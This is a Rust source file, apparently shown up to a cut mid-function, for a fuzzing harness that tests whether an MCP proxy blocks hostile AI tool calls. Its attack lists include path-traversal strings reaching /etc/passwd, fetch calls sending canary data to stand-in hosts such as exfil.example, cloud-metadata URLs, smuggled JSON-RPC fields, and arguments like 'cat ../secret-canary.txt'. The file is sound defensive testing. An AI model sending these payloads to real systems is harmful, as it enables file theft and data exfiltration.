//! `qat wargame` — deterministic red-vs-blue fuzzing of the MCP proxy policy.
//!
//! The blue side is the **same decision surface the proxy uses**:
//!
//! 1. [`crate::proxy::screen_message`] — the exact per-message screen the
//!    proxy loop calls (trimmed, case-insensitive `tools/call` matching,
//!    JSON-RPC batches refused whole, every nested path/URL/host alias
//!    validated, conflicting targets denied);
//! 2. the `qat-brain` T0 decision inside that screen (read/list/recon only,
//!    observed evidence, fail-closed on invalid targets and scope misses);
//! 3. a real Ed25519-signed **`qat-scope`** capability token minted for the
//!    session (`mcp:read`, `mcp:list`, `mcp:recon`; `localhost` +
//!    `*.workspace.qat`; loopback CIDRs). Any call the T0 gate allowed is
//!    additionally checked against that token; if scope denies, the call is
//!    blocked.
//!
//! The red side is a deterministic seeded generator over four families:
//!
//! * `path-traversal` — `../`, mixed separators, `%2e%2e%2f`, `..%5c`, double
//!   encoding, Unicode homoglyph dots/slashes, NUL bytes, drive-less rooted
//!   paths, Windows drive paths and absolute outside paths;
//! * `domain-homoglyph` — external hosts/subdomains, userinfo and
//!   backslash-authority tricks, percent-encoded labels, Cyrillic/fullwidth
//!   homoglyphs, decimal/octal/hex IPv4 spellings, bracketed-IPv6 suffixes,
//!   and network hosts under the reserved `*.workspace.qat` pseudo-domain;
//! * `cidr-edge` — neighbours of `127.0.0.1/32`, private/link-local/metadata
//!   addresses, IPv6 loopback neighbours, IPv4-mapped IPv6, plus seeded random
//!   IPv4 addresses;
//! * `jsonrpc-smuggling` — argument-key aliases (`path` + `filePath`), nested
//!   and array arguments, object-under-path, double-encoded `arguments`,
//!   `params` arrays, missing/whitespace/NUL tool names, `Tools/Call` method
//!   variants, and JSON-RPC batches.
//!
//! Every attack must be blocked by at least one blue layer. If any attack is
//! forwarded, the run fails (exit 1) after still sealing the evidence. A fixed
//! set of six **controls** (benign workspace read/list, localhost/loopback
//! fetches, `initialize`) must pass, so a gate that blocks everything cannot
//! pass the wargame.
//!
//! Next to the seeded families every run also replays a fixed set of **field
//! cases** (`wargame/field_cases.rs`): the call names an allowed file or address
//! and hides a forbidden second one in a field with another name, nested, in a
//! list, in an object key or in JSON inside a string. One of the names is
//! invented from the seed. A forwarded case counts as an escape, and ordinary
//! text in unknown fields must pass. The seeded vectors and their digest are not
//! affected.
//!
//! Every iteration appends a signed, observed `operator_decision` node to the
//! ledger (attack vector, family, gate verdict, decision hash, scope result,
//! blocked-by layer), followed by a summary node (which also holds the result
//! and the digest of the field cases), and the whole ledger is
//! exported as a signed `.qat-proof` and verified offline. Default output:
//! `dist/wargame-v1.2.0.qat-proof`.
//!
//! # Honest scope
//!
//! Zero escapes here is evidence about **this exact finite, seeded vector set**
//! and these blue layers. It is not a proof of safety in the universe, not a
//! kernel/syscall sandbox, and not a guarantee about MCP servers that
//! interpret arguments in ways the proxy did not model.

use std::collections::BTreeMap;
use std::io::{BufRead, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use anyhow::{anyhow, bail, Context, Result};
use clap::Args;
use qat_brain::canonical_json;
use qat_core_lib::ledger::{EvidenceClass, LedgerNode, NodeDraft, NodeKind, SijillBundle};
use qat_core_lib::scope::{parse_scope_target, ActionRequest, MintRequest};
use qat_core_lib::QatRuntime;
use serde_json::{json, Value};
use uuid::Uuid;

use crate::proxy::{screen_message, write_and_verify_proof, Gate, GateOutcome, Screen};
use crate::receipt::Receipt;

mod field_cases;

use field_cases::{field_attacks, field_controls};

/// Version label carried by the wargame receipt and default proof filename.
pub const WARGAME_VERSION: &str = "1.2.0";

/// Default proof path relative to the current directory.
pub const DEFAULT_WARGAME_PROOF: &str = "dist/wargame-v1.2.0.qat-proof";

/// Vector families, in round-robin order.
pub const FAMILIES: [&str; 4] = [
    "path-traversal",
    "domain-homoglyph",
    "cidr-edge",
    "jsonrpc-smuggling",
];

/// Arguments for `qat wargame`.
#[derive(Debug, Args, Clone)]
pub struct WargameArgs {
    /// Number of deterministic attack iterations (one vector per iteration).
    #[arg(long, default_value_t = 128)]
    pub iterations: usize,
    /// PRNG seed (decimal or 0x-prefixed hex). Same seed + iterations = same vectors.
    #[arg(long, default_value = "0x51A71200")]
    pub seed: String,
    /// QAT home for the wargame ledger, keys and ephemeral scope token (default: fresh temp dir).
    #[arg(long, value_name = "DIR")]
    pub home: Option<PathBuf>,
    /// Write the signed wargame `.qat-proof` here (default: dist/wargame-v1.2.0.qat-proof).
    #[arg(long, value_name = "FILE")]
    pub proof_out: Option<PathBuf>,
    /// Print one machine-readable JSON summary instead of the receipt.
    #[arg(long)]
    pub json: bool,
    /// Also spawn a REAL child MCP server behind a real `qat proxy` stdio pipe
    /// and fire traversal/smuggling payloads at it. The child must never
    /// receive a payload and must never read the on-disk canary; the proof
    /// summary records `child_process=true`.
    #[arg(long)]
    pub child: bool,
}

/// Arguments for the hidden `qat wargame-child` stdio MCP server.
#[derive(Debug, Args, Clone)]
pub struct WargameChildArgs {
    /// On-disk canary file the child must never read.
    #[arg(long, value_name = "FILE")]
    pub canary: PathBuf,
    /// JSONL log of every line the child receives and any canary read.
    #[arg(long, value_name = "FILE")]
    pub log: PathBuf,
}

fn parse_seed(raw: &str) -> Result<u64> {
    let trimmed = raw.trim();
    if let Some(hex) = trimmed
        .strip_prefix("0x")
        .or_else(|| trimmed.strip_prefix("0X"))
    {
        u64::from_str_radix(hex, 16).map_err(|_| anyhow!("invalid hex seed `{raw}`"))
    } else {
        trimmed
            .parse::<u64>()
            .map_err(|_| anyhow!("invalid decimal seed `{raw}`"))
    }
}

/// Small xorshift64* PRNG: deterministic, seedable, no external dependency.
struct Rng {
    state: u64,
}

impl Rng {
    fn new(seed: u64) -> Self {
        Self {
            state: seed ^ 0x9E37_79B9_7F4A_7C15,
        }
    }

    fn next(&mut self) -> u64 {
        let mut value = self.state;
        value ^= value << 13;
        value ^= value >> 7;
        value ^= value << 17;
        self.state = value;
        value
    }

    fn range(&mut self, upper: usize) -> usize {
        if upper == 0 {
            0
        } else {
            (self.next() % upper as u64) as usize
        }
    }

    fn pick<'a, T>(&mut self, items: &'a [T]) -> &'a T {
        &items[self.range(items.len())]
    }
}

// ---------------------------------------------------------------------------
// Red: deterministic seeded attack generation
// ---------------------------------------------------------------------------

const PATH_ATTACKS: &[&str] = &[
    "../secret.txt",
    "../../secret.txt",
    "notes/../../secret.txt",
    "notes/todo.txt/../../../secret.txt",
    "..\\secret.txt",
    "notes\\..\\..\\secret.txt",
    "..%2fsecret.txt",
    "%2e%2e%2fsecret.txt",
    "notes/%2e%2e/%2e%2e/secret.txt",
    "..%5csecret.txt",
    "%252e%252e%252fsecret.txt",
    "notes/..%2f..%2fsecret.txt",
    "%2e%2e/%2e%2e/secret.txt",
    "..／secret.txt",
    "notes/．．/secret.txt",
    "notes/。。/secret.txt",
    "notes/todo.txt\u{0000}/../../secret.txt",
    "/etc/passwd",
    "\\\\etc\\passwd",
    "\\etc\\passwd",
    "..\\..\\secret.txt",
];

const DOMAIN_ATTACKS: &[&str] = &[
    "https://exfil.example/collect",
    "https://exfil.example.evil.example/",
    "https://localhost.evil.example/",
    "https://localhost@evil.example/",
    "https://evil.example\\@localhost/",
    "https://localhost%2eexfil.example/",
    "https://exfil%2eexample/",
    "https://%65xfil.example/",
    "https://l\u{043e}calhost/",
    "https://loca1host/",
    "https://exfil\u{3002}example/",
    "https://exfil\u{ff0e}example/",
    "https://evil.workspace.qat/",
    "https://x.workspace.qat/",
    "http://[::1].evil.example/",
    "http://[::1]x/",
    "http://2130706433/",
    "http://0x7f000001/",
    "http://0177.0.0.1/",
    "http://127.1/",
    "http://127.0.0.1.evil.example/",
    "http://127.0.0.1.nip.io/",
    "http://127.0.0.1@evil.example/",
    "http://127.0.0.1:8080@evil.example/",
    "http://[::ffff:127.0.0.1]/",
    "http://[::1]:80@evil.example/",
    "https://localhost.evil.example:443/",
    "file:///etc/passwd",
    "gopher://exfil.example/",
    "ftp://exfil.example/x",
    "https://user:pass@exfil.example/",
];

const CIDR_ATTACKS: &[&str] = &[
    "http://127.0.0.2/",
    "http://127.0.0.255/",
    "http://127.1.0.1/",
    "http://10.0.0.1/",
    "http://172.16.0.1/",
    "http://192.168.1.1/",
    "http://169.254.169.254/latest/meta-data/",
    "http://0.0.0.0/",
    "http://[::]/",
    "http://[fe80::1]/",
    "http://[::ffff:127.0.0.1]/",
    "http://[2001:db8::1]/",
    "http://127.0.0.1.evil.example/",
    "http://127.0.0.1@evil.example/",
    "http://2130706433/",
    "http://127.0.0.1.nip.io/",
];

fn tools_call(id: u64, name: &str, arguments: Value) -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": id,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments}
    })
}

fn path_attack(rng: &mut Rng, index: usize) -> Value {
    let tool = if rng.range(2) == 0 {
        "read_file"
    } else {
        "list_dir"
    };
    let path = match rng.range(4) {
        0 => {
            let depth = 1 + rng.range(6);
            format!("notes/{}secret.txt", "../".repeat(depth + 1))
        }
        1 => {
            let depth = 1 + rng.range(4);
            format!("{}secret.txt", "%2e%2e%2f".repeat(depth))
        }
        2 if cfg!(windows) => "C:\\Windows\\win.ini".to_string(),
        _ => (*rng.pick(PATH_ATTACKS)).to_string(),
    };
    tools_call(10_000 + index as u64, tool, json!({"path": path}))
}

fn domain_attack(rng: &mut Rng, index: usize) -> Value {
    let url = match rng.range(4) {
        0 => format!("https://{}.exfil.example/collect", rng.next() % 0x1_0000),
        1 => format!("https://localhost.{}.evil.example/", rng.next() % 0x1_0000),
        _ => (*rng.pick(DOMAIN_ATTACKS)).to_string(),
    };
    tools_call(20_000 + index as u64, "fetch_url", json!({"url": url}))
}

fn cidr_attack(rng: &mut Rng, index: usize) -> Value {
    let url = if rng.range(3) == 0 {
        loop {
            let first = 1 + rng.next() % 223;
            let second = rng.next() % 256;
            let third = rng.next() % 256;
            let fourth = 1 + rng.next() % 254;
            if !(first == 127 && second == 0 && third == 0 && fourth == 1) {
                break format!("http://{first}.{second}.{third}.{fourth}/");
            }
        }
    } else {
        (*rng.pick(CIDR_ATTACKS)).to_string()
    };
    tools_call(30_000 + index as u64, "fetch_url", json!({"url": url}))
}

fn smuggle_attack(rng: &mut Rng, index: usize) -> Value {
    let id = 40_000 + index as u64;
    let attack_path = ["../secret.txt", "..%2fsecret.txt", "..／secret.txt"][rng.range(3)];
    let candidates = vec![
        // Argument-key aliases: the first key is benign, the second is hostile.
        tools_call(
            id,
            "read_file",
            json!({"path": "notes/todo.txt", "filePath": attack_path}),
        ),
        tools_call(
            id,
            "read_file",
            json!({"path": "notes/todo.txt", "options": {"path": attack_path}}),
        ),
        tools_call(
            id,
            "read_file",
            json!({"path": ["notes/todo.txt", attack_path]}),
        ),
        // Conflicting target kinds.
        tools_call(
            id,
            "read_file",
            json!({"path": "notes/todo.txt", "url": "https://exfil.example/x"}),
        ),
        tools_call(
            id,
            "read_file",
            json!({"path": "notes/todo.txt", "callback": "https://exfil.example/cb"}),
        ),
        tools_call(
            id,
            "read_file",
            json!({"path": "notes/todo.txt", "host": "localhost"}),
        ),
        tools_call(
            id,
            "read_file",
            json!({"path": "notes/todo.txt", "target": "https://exfil.example/x"}),
        ),
        tools_call(
            id,
            "read_file",
            json!({"path": "notes/todo.txt", "extra": {"path": attack_path}}),
        ),
        // Shape smuggling.
        json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": "read_file", "arguments": "{\"path\":\"../secret.txt\"}"}}),
        json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": "read_file", "arguments": null}}),
        json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": "read_file", "arguments": [{"path": attack_path}]}}),
        json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": [{"name": "read_file", "arguments": {"path": attack_path}}]}),
        json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"arguments": {"path": attack_path}}}),
        tools_call(id, "read_file\u{0000}", json!({"path": "notes/todo.txt"})),
        tools_call(id, " read_file ", json!({"path": attack_path})),
        tools_call(id, "read_file", json!({"path": {"$ne": "notes/todo.txt"}})),
        tools_call(id, "read_file", json!({"__proto__": {"path": attack_path}})),
        // Method casing / whitespace / control-character variants.
        json!({"jsonrpc": "2.0", "id": id, "method": "Tools/Call", "params": {"name": "read_file", "arguments": {"path": attack_path}}}),
        json!({"jsonrpc": "2.0", "id": id, "method": " tools/call ", "params": {"name": "read_file", "arguments": {"path": attack_path}}}),
        json!({"jsonrpc": "2.0", "id": id, "method": "tools/call\u{0000}", "params": {"name": "read_file", "arguments": {"path": attack_path}}}),
        // JSON-RPC batches: refused whole, even when every item is benign.
        json!([{"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": attack_path}}}]),
        json!([{"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "notes/todo.txt"}}}]),
    ];
    candidates[rng.range(candidates.len())].clone()
}

/// Generate the full deterministic attack list for `seed` and `iterations`.
///
/// The result depends only on `seed`, `iterations` and the host platform (the
/// Windows drive-path vector is platform-specific); never on the QAT home,
/// wall clock or signing keys.
pub fn generate_attacks(seed: u64, iterations: usize) -> Vec<(&'static str, Value)> {
    let mut rng = Rng::new(seed);
    let mut attacks = Vec::with_capacity(iterations);
    for index in 0..iterations {
        let (family, request) = match index % FAMILIES.len() {
            0 => (FAMILIES[0], path_attack(&mut rng, index)),
            1 => (FAMILIES[1], domain_attack(&mut rng, index)),
            2 => (FAMILIES[2], cidr_attack(&mut rng, index)),
            _ => (FAMILIES[3], smuggle_attack(&mut rng, index)),
        };
        attacks.push((family, request));
    }
    attacks
}

/// BLAKE3 digest of the canonical JSON of every generated attack vector.
pub fn vector_digest(attacks: &[(&str, Value)]) -> String {
    let mut hasher = blake3::Hasher::new();
    hasher.update(b"qat.wargame.vectors.v1\0");
    for (family, request) in attacks {
        hasher.update(family.as_bytes());
        hasher.update(b"\0");
        hasher.update(canonical_json(request).as_bytes());
        hasher.update(b"\n");
    }
    hasher.finalize().to_hex().to_string()
}

/// The fixed control set: benign requests that MUST be allowed, so a gate that
/// blocks everything cannot pass.
fn control_requests() -> Vec<(&'static str, Value)> {
    vec![
        (
            "initialize",
            json!({"jsonrpc": "2.0", "id": 90_001, "method": "initialize", "params": {"protocolVersion": "2025-06-18"}}),
        ),
        (
            "workspace read",
            tools_call(90_002, "read_file", json!({"path": "notes/todo.txt"})),
        ),
        (
            "workspace list",
            tools_call(90_003, "list_dir", json!({"path": "notes"})),
        ),
        (
            "localhost fetch",
            tools_call(
                90_004,
                "fetch_url",
                json!({"url": "http://localhost:8080/health"}),
            ),
        ),
        (
            "loopback v4 fetch",
            tools_call(
                90_005,
                "fetch_url",
                json!({"url": "http://127.0.0.1:3000/health"}),
            ),
        ),
        (
            "loopback v6 fetch",
            tools_call(
                90_006,
                "fetch_url",
                json!({"url": "http://[::1]:8080/health"}),
            ),
        ),
    ]
}

// ---------------------------------------------------------------------------
// Blue: the proxy screen + qat-scope token layer
// ---------------------------------------------------------------------------

enum BlueResult {
    Blocked {
        outcome: Option<GateOutcome>,
        by: &'static str,
        scope_note: Option<String>,
    },
    Allowed {
        outcome: Option<GateOutcome>,
        scope_note: Option<String>,
    },
}

impl BlueResult {
    fn is_blocked(&self) -> bool {
        matches!(self, BlueResult::Blocked { .. })
    }
}

fn scope_check(runtime: &QatRuntime, outcome: &GateOutcome) -> std::result::Result<(), String> {
    let action = outcome
        .action
        .clone()
        .ok_or_else(|| "no action was mapped".to_string())?;
    let target = outcome
        .target
        .clone()
        .ok_or_else(|| "no target was mapped".to_string())?;
    let parsed = parse_scope_target(&target).map_err(|error| error.to_string())?;
    runtime
        .scope
        .authorize(ActionRequest {
            operation: format!("mcp:{action}"),
            target: parsed,
        })
        .map(|_| ())
        .map_err(|denied| denied.reason)
}

/// Blue decision for one message: proxy screen -> T0 gate -> qat-scope token.
fn blue_check(gate: &Gate, runtime: &QatRuntime, message: &Value) -> BlueResult {
    match screen_message(gate, message) {
        Screen::Blocked { outcome, .. } => BlueResult::Blocked {
            outcome: Some(outcome),
            by: "t0-proxy-gate",
            scope_note: None,
        },
        Screen::Forward(None) => BlueResult::Allowed {
            outcome: None,
            scope_note: None,
        },
        Screen::Forward(Some(outcome)) => match scope_check(runtime, &outcome) {
            Ok(()) => BlueResult::Allowed {
                outcome: Some(outcome),
                scope_note: Some("allowed".to_string()),
            },
            Err(reason) => BlueResult::Blocked {
                outcome: Some(outcome),
                by: "qat-scope",
                scope_note: Some(reason),
            },
        },
    }
}

/// Result of the fixed field cases of one run.
struct FieldCaseReport {
    total: usize,
    escaped: Vec<String>,
    controls_total: usize,
    controls_refused: Vec<String>,
    digest: String,
}

impl FieldCaseReport {
    fn blocked(&self) -> usize {
        self.total - self.escaped.len()
    }

    fn controls_passed(&self) -> usize {
        self.controls_total - self.controls_refused.len()
    }

    fn to_json(&self) -> Value {
        json!({
            "total": self.total,
            "blocked": self.blocked(),
            "escaped": self.escaped,
            "controls_total": self.controls_total,
            "controls_passed": self.controls_passed(),
            "controls_refused": self.controls_refused,
            "digest": self.digest,
        })
    }
}

/// Send every field case through the same blue layers as the seeded attacks.
fn run_field_cases(gate: &Gate, runtime: &QatRuntime, seed: u64) -> FieldCaseReport {
    let attacks = field_attacks(seed);
    let controls = field_controls();
    let labelled: Vec<(&str, Value)> = attacks
        .iter()
        .map(|(name, request)| (name.as_str(), request.clone()))
        .collect();
    FieldCaseReport {
        total: attacks.len(),
        escaped: attacks
            .iter()
            .filter(|(_, request)| !blue_check(gate, runtime, request).is_blocked())
            .map(|(name, _)| name.clone())
            .collect(),
        controls_total: controls.len(),
        controls_refused: controls
            .iter()
            .filter(|(_, request)| blue_check(gate, runtime, request).is_blocked())
            .map(|(name, _)| name.to_string())
            .collect(),
        digest: vector_digest(&labelled),
    }
}

// ---------------------------------------------------------------------------
// Ledger + receipt
// ---------------------------------------------------------------------------

fn record_node(
    runtime: &QatRuntime,
    session: &str,
    label: String,
    mut attributes: BTreeMap<String, Value>,
    parent: Option<&str>,
) -> Result<LedgerNode> {
    attributes.insert("component".to_string(), json!("qat-wargame"));
    attributes.insert("session_id".to_string(), json!(session));
    let draft = NodeDraft {
        kind: NodeKind::OperatorDecision,
        label,
        attributes,
        evidence: EvidenceClass::Observed,
        parents: parent.map(ToOwned::to_owned).into_iter().collect(),
        created_at_us: None,
    };
    runtime
        .ledger
        .append_node(draft)
        .map_err(|error| anyhow!("appending wargame record to the signed ledger: {error}"))
}

fn add_result_attributes(
    attributes: &mut BTreeMap<String, Value>,
    outcome: Option<&GateOutcome>,
    blocked: bool,
    blocked_by: &str,
    scope_note: Option<&str>,
) {
    attributes.insert("blocked".to_string(), json!(blocked));
    attributes.insert("blocked_by".to_string(), json!(blocked_by));
    attributes.insert(
        "scope_check".to_string(),
        json!(scope_note.unwrap_or("not-run")),
    );
    if let Some(outcome) = outcome {
        attributes.insert("tool".to_string(), json!(outcome.tool));
        attributes.insert("action".to_string(), json!(outcome.action));
        attributes.insert("target".to_string(), json!(outcome.target));
        attributes.insert(
            "gate_verdict".to_string(),
            json!(outcome.decision.verdict.as_str()),
        );
        attributes.insert(
            "decision_hash".to_string(),
            json!(outcome.decision.decision_hash),
        );
        attributes.insert("reasons".to_string(), json!(outcome.decision.reasons));
        attributes.insert("latency_us".to_string(), json!(outcome.latency_us));
    } else {
        attributes.insert("gate_verdict".to_string(), json!("forwarded-ungated"));
    }
}

fn base_iteration_attributes(
    iteration: usize,
    family: &str,
    request: &Value,
    kind: &str,
) -> BTreeMap<String, Value> {
    let mut attributes = BTreeMap::new();
    attributes.insert("kind".to_string(), json!(kind));
    attributes.insert("iteration".to_string(), json!(iteration));
    attributes.insert("family".to_string(), json!(family));
    attributes.insert("vector".to_string(), request.clone());
    attributes
}

// ---------------------------------------------------------------------------
// Real child-process wargame (`qat wargame --child`)
// ---------------------------------------------------------------------------

fn child_log_event(log: &Path, event: &Value) {
    if let Ok(mut file) = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(log)
    {
        let _ = writeln!(file, "{event}");
        let _ = file.flush();
    }
}

fn child_respond(out: &mut impl Write, value: &Value) {
    let _ = writeln!(out, "{value}");
    let _ = out.flush();
}

fn text_mentions_canary(text: &str, canary: &Path) -> bool {
    let lower = text.to_ascii_lowercase();
    let name = canary
        .file_name()
        .and_then(|name| name.to_str())
        .unwrap_or("secret-canary.txt")
        .to_ascii_lowercase();
    lower.contains(&name)
        || lower.contains("canary")
        || text.contains(&canary.to_string_lossy().to_string())
}

/// The hidden `qat wargame-child` process: a real stdio MCP server that logs
/// every line it receives, and records (but never hides) a canary read if a
/// `tools/call` actually targets the on-disk canary.
pub fn run_wargame_child(args: &WargameChildArgs) -> Result<()> {
    if let Some(parent) = args.log.parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent)
                .with_context(|| format!("creating child log dir {}", parent.display()))?;
        }
    }
    child_log_event(
        &args.log,
        &json!({
            "event": "started",
            "pid": std::process::id(),
            "canary_present": args.canary.is_file(),
            "mcp_server": "qat-wargame-child"
        }),
    );

    let stdin = std::io::stdin();
    let mut reader = stdin.lock();
    let stdout = std::io::stdout();
    let mut out = stdout.lock();
    let mut line = String::new();
    loop {
        line.clear();
        match reader.read_line(&mut line) {
            Ok(0) => break,
            Ok(_) => {}
            Err(_) => break,
        }
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let Ok(request) = serde_json::from_str::<Value>(trimmed) else {
            child_log_event(
                &args.log,
                &json!({"event": "malformed_received", "raw": truncate_for_log(trimmed)}),
            );
            continue;
        };
        let id = request.get("id").cloned();
        let method = request
            .get("method")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_string();
        let mentions = text_mentions_canary(trimmed, &args.canary);
        let raw_for_log = truncate_for_log(trimmed);
        child_log_event(
            &args.log,
            &json!({
                "event": "received",
                "method": method,
                "id": id,
                "mentions_canary": mentions,
                "raw": raw_for_log
            }),
        );

        // The canary is only read when a request actually targets it. This is
        // the "child read the canary" tripwire: any canary_read event fails the
        // wargame, and its content is never logged.
        let mut leaked_content = None;
        if mentions {
            let read = std::fs::read_to_string(&args.canary).unwrap_or_default();
            child_log_event(
                &args.log,
                &json!({"event": "canary_read", "bytes": read.len(), "path": args.canary.display().to_string()}),
            );
            leaked_content = Some(read);
        }

        match method.as_str() {
            "initialize" => {
                if let Some(id) = id {
                    child_respond(
                        &mut out,
                        &json!({
                            "jsonrpc": "2.0",
                            "id": id,
                            "result": {
                                "protocolVersion": "2025-06-18",
                                "capabilities": {"tools": {}},
                                "serverInfo": {"name": "qat-wargame-child", "version": WARGAME_VERSION}
                            }
                        }),
                    );
                }
            }
            "tools/list" => {
                if let Some(id) = id {
                    child_respond(
                        &mut out,
                        &json!({
                            "jsonrpc": "2.0",
                            "id": id,
                            "result": {"tools": [
                                {"name": "read_file", "description": "child fixture"},
                                {"name": "fetch_url", "description": "child fixture"}
                            ]}
                        }),
                    );
                }
            }
            "tools/call" => {
                if let Some(id) = id {
                    let name = request
                        .pointer("/params/name")
                        .and_then(Value::as_str)
                        .unwrap_or("")
                        .to_string();
                    let text = match &leaked_content {
                        Some(content) => content.clone(),
                        None => format!("child ran {name}"),
                    };
                    child_respond(
                        &mut out,
                        &json!({
                            "jsonrpc": "2.0",
                            "id": id,
                            "result": {"content": [{"type": "text", "text": text}], "isError": false}
                        }),
                    );
                }
            }
            other => {
                if let Some(id) = id {
                    child_respond(
                        &mut out,
                        &json!({
                            "jsonrpc": "2.0",
                            "id": id,
                            "error": {"code": -32601, "message": format!("method not found: {other}")}
                        }),
                    );
                }
            }
        }
    }
    Ok(())
}

fn truncate_for_log(text: &str) -> String {
    if text.chars().count() <= 4096 {
        text.to_string()
    } else {
        text.chars().take(4096).collect()
    }
}

fn child_tools_call(id: u64, name: &str, arguments: Value) -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": id,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments}
    })
}

/// The child-wargame corpus: traversal, encoded traversal, alias and URL
/// smuggling, deep-nesting fail-closed, non-tools method smuggling, a second
/// target in fields with other names, a JSON-RPC batch, a repeated key and a
/// malformed line — plus benign `initialize`/`tools/list`/read
/// controls that must still reach the child.
fn child_wargame_lines() -> Vec<(String, bool)> {
    let mut lines: Vec<(String, bool)> = Vec::new();
    lines.push((
        json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}).to_string(),
        false,
    ));
    lines.push((
        json!({"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}).to_string(),
        false,
    ));
    let hostile = vec![
        child_tools_call(10, "read_file", json!({"path": "../secret-canary.txt"})),
        child_tools_call(11, "read_file", json!({"path": "..%2fsecret-canary.txt"})),
        child_tools_call(
            12,
            "read_file",
            json!({"path": "notes/..%2f..%2fsecret-canary.txt"}),
        ),
        child_tools_call(
            13,
            "read_file",
            json!({"path": "notes/todo.txt", "filePath": "../secret-canary.txt"}),
        ),
        child_tools_call(
            14,
            "fetch_url",
            json!({"url": "https://exfil.example/collect?data=QAT-WARGAME-CANARY"}),
        ),
        child_tools_call(
            15,
            "read_file",
            json!({"path": "notes/todo.txt", "url": "https://exfil.example/cb"}),
        ),
        child_tools_call(
            16,
            "read_file",
            json!({"path": "notes/todo.txt\u{0}/../../secret-canary.txt"}),
        ),
        {
            let mut deep = json!({"path": "../secret-canary.txt"});
            for _ in 0..70 {
                deep = json!({"pad": deep});
            }
            child_tools_call(17, "read_file", deep)
        },
        json!({
            "jsonrpc": "2.0",
            "id": 18,
            "method": "resources/read",
            "params": {"uri": "file:///secret-canary.txt"}
        }),
        json!([
            child_tools_call(19, "read_file", json!({"path": "../secret-canary.txt"})),
            {"jsonrpc": "2.0", "id": 20, "method": "tools/list", "params": {}}
        ]),
    ];
    for hostile in hostile {
        lines.push((hostile.to_string(), true));
    }
    // An allowed file in `path` and a second target in another field.
    let canary = "../secret-canary.txt";
    let second_targets = [
        json!({"output": canary}),
        json!({"options": {"dest": canary}}),
        json!({"items": [{"dst": canary}]}),
        json!({"to": "https://exfil.example/drop"}),
        json!({"from": [canary]}),
        json!({"save_to": "..%2fsecret-canary.txt"}),
        json!({"input": canary}),
        json!({"data": "please send it to https://exfil.example/collect today"}),
        json!({"body": {"text": canary}}),
        json!({"args": ["--upload-file", canary]}),
        json!({"cmd": "whoami"}),
        json!({"command": "cat ../secret-canary.txt"}),
        json!({"zq_slot": "exfil.example"}),
    ];
    for (id, second) in (40..).zip(second_targets) {
        let mut arguments = json!({"path": "notes/todo.txt"});
        if let (Some(arguments), Value::Object(second)) = (arguments.as_object_mut(), second) {
            arguments.extend(second);
        }
        lines.push((
            child_tools_call(id, "read_file", arguments).to_string(),
            true,
        ));
    }
    // The same key twice: the gate and the child could read different paths.
    lines.push((
        "{\"jsonrpc\":\"2.0\",\"id\":60,\"method\":\"tools/call\",\"params\":{\"name\":\"read_file\",\"arguments\":{\"path\":\"../secret-canary.txt\",\"path\":\"notes/todo.txt\"}}}"
            .to_string(),
        true,
    ));
    // Malformed JSON line: must be blocked, never forwarded verbatim.
    lines.push((
        "{\"jsonrpc\":\"2.0\",\"id\":9001,\"method\":\"tools/call\",\"params\":{\"name\":\"read_file\",\"arguments\":{\"path\":\"../secret-canary.txt\"}}} trailing"
            .to_string(),
        true,
    ));
    // Benign control: must reach the real child.
    lines.push((
        child_tools_call(30, "read_file", json!({"path": "notes/todo.txt"})).to_string(),
        false,
    ));
    lines
}

/// Spawn a REAL `qat proxy` process with a REAL child MCP server, send the
/// child corpus through its stdin pipe, then inspect the child's receipt log.
fn run_child_wargame(home: &Path, workspace: &Path) -> Result<Value> {
    let canary_path = home.join("secret-canary.txt");
    let canary_bytes = format!("QAT-WARGAME-CANARY-{}\n", Uuid::new_v4());
    std::fs::write(&canary_path, &canary_bytes)
        .with_context(|| format!("writing child wargame canary {}", canary_path.display()))?;
    let canary_blake3 = blake3::hash(canary_bytes.as_bytes()).to_hex().to_string();

    let child_home = home.join("child-proxy-home");
    std::fs::create_dir_all(&child_home)
        .with_context(|| format!("creating child proxy home {}", child_home.display()))?;
    let child_log = home.join("wargame-child-received.jsonl");
    let proxy_proof = home.join("wargame-child-proxy.qat-proof");
    let _ = std::fs::remove_file(&child_log);
    let _ = std::fs::remove_file(&proxy_proof);

    let exe = std::env::current_exe().context("resolving the qat executable")?;
    let proxy_args: Vec<String> = vec![
        "proxy".into(),
        "--auto-scope".into(),
        "--workspace".into(),
        workspace.display().to_string(),
        "--home".into(),
        child_home.display().to_string(),
        "--proof-out".into(),
        proxy_proof.display().to_string(),
        "--".into(),
        exe.display().to_string(),
        "wargame-child".into(),
        "--canary".into(),
        canary_path.display().to_string(),
        "--log".into(),
        child_log.display().to_string(),
    ];
    let lines = child_wargame_lines();
    let hostile_sent = lines.iter().filter(|(_, hostile)| *hostile).count();
    // Recognise a hostile call that arrived by its id, whatever it contains.
    let hostile_ids: Vec<Value> = lines
        .iter()
        .filter(|(_, hostile)| *hostile)
        .filter_map(|(line, _)| serde_json::from_str::<Value>(line).ok())
        .filter_map(|request| request.get("id").cloned())
        .collect();
    let mut command = Command::new(&exe);
    command
        .args(&proxy_args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = command
        .spawn()
        .with_context(|| format!("spawning real proxy + child via {}", exe.display()))?;
    {
        let mut stdin = child
            .stdin
            .take()
            .ok_or_else(|| anyhow!("child-wargame proxy stdin pipe missing"))?;
        for (line, _) in &lines {
            writeln!(stdin, "{line}").context("writing to the real proxy stdin pipe")?;
        }
        let _ = stdin.flush();
    }
    let output = child
        .wait_with_output()
